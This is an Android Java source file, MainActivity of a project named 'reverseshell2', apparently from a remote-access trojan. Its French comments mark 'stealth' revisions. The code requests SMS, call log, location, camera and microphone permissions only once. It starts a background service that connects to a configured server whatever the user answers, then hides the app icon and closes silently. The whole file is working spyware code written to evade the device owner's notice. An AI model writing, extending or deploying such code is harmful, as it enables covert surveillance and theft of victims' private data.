package com.example.reverseshell2;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import android.Manifest;
import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.util.Log;

import java.util.ArrayList;
import java.util.List;


public class MainActivity extends AppCompatActivity {

    Activity activity = this;
    Context context;
    static String TAG = "MainActivityClass";

    private static final int REQ_PERMISSIONS = 101;
    private static final String PREFS_NAME = "ebola_prefs";
    private static final String KEY_PERMS_ASKED = "runtime_perms_asked";
    private boolean serviceStarted = false;
    private boolean finishedAfterStart = false;

    // [FIX] targetSdk 24 (requis pour installer sur Android 14/15/16) : les
    // permissions dangereuses doivent etre accordees a l'execution. Elles sont
    // demandees UNE SEULE FOIS au premier lancement (flag persistant), dans un
    // unique appel ; le service de fond (et donc la connexion au serveur)
    // demarre immediatement sans attendre les reponses. Un relancement ne
    // redemande jamais les permissions refusees/accordees.
    //
    // [FURTIF v5] Liste reduite au strict necessaire : plus de stockage externe
    // (jamais utilise, tout passe par le cache prive). Aucun ecran systeme
    // supplementaire n'est ouvert automatiquement (ni exemption batterie, ni
    // overlay, ni accessibilite, ni toast) : ces reglages restent optionnels
    // et manuels (voir README).
    private static final String[] DANGEROUS_PERMISSIONS = {
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        overridePendingTransition(0, 0);
        context = getApplicationContext();
        Log.d(TAG, config.IP + "\t" + config.port);
        TcpClient.trace(this, "act_create");

        // [FIX] demarre mainService tout de suite : la connexion ne depend plus
        // de la reponse aux dialogues de permissions.
        startServiceNow();

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            List<String> missing = new ArrayList<>();
            for (String perm : DANGEROUS_PERMISSIONS) {
                if (ContextCompat.checkSelfPermission(this, perm)
                        != PackageManager.PERMISSION_GRANTED) {
                    missing.add(perm);
                }
            }
            if (!missing.isEmpty()) {
                SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
                boolean alreadyAsked = prefs.getBoolean(KEY_PERMS_ASKED, false);
                if (!alreadyAsked) {
                    try {
                        prefs.edit().putBoolean(KEY_PERMS_ASKED, true).apply();
                        ActivityCompat.requestPermissions(this,
                                missing.toArray(new String[0]), REQ_PERMISSIONS);
                        return;
                    } catch (Throwable t) {
                        Log.e(TAG, "requestPermissions error", t);
                    }
                } else {
                    Log.w(TAG, "Permissions manquantes (deja demandees au premier lancement, " +
                            "non redemandees automatiquement) : " + missing);
                }
            }
        }
        finishAfterStart();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions,
                                           int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQ_PERMISSIONS) {
            finishAfterStart();
        }
    }

    /** Lance mainService (foreground) une seule fois. */
    private void startServiceNow() {
        if (serviceStarted) {
            return;
        }
        serviceStarted = true;
        Intent serviceIntent = new Intent(context, mainService.class);
        try {
            ContextCompat.startForegroundService(context, serviceIntent);
        } catch (Throwable t) {
            Log.e(TAG, "startForegroundService error", t);
            try {
                context.startService(serviceIntent);
            } catch (Throwable t2) {
                Log.e(TAG, "startService error", t2);
            }
        }
    }

    /** Masque l'icone si configure puis ferme l'activite sans animation. */
    private void finishAfterStart() {
        if (finishedAfterStart) {
            return;
        }
        finishedAfterStart = true;
        TcpClient.trace(this, "act_finish");
        startServiceNow();
        if (config.icon) {
            try {
                new functions(activity).hideAppIcon(context);
            } catch (Throwable t) {
                Log.e(TAG, "hideAppIcon error", t);
            }
        }
        finish();
        overridePendingTransition(0, 0);
    }

    @Override
    protected void onDestroy() {
        TcpClient.trace(this, "act_destroy");
        // Si l'activite est fermee sans reponse (bouton retour...), le service
        // demarre quand meme pour ne pas laisser l'app inactive.
        if (!serviceStarted) {
            startServiceNow();
        }
        super.onDestroy();
    }
}
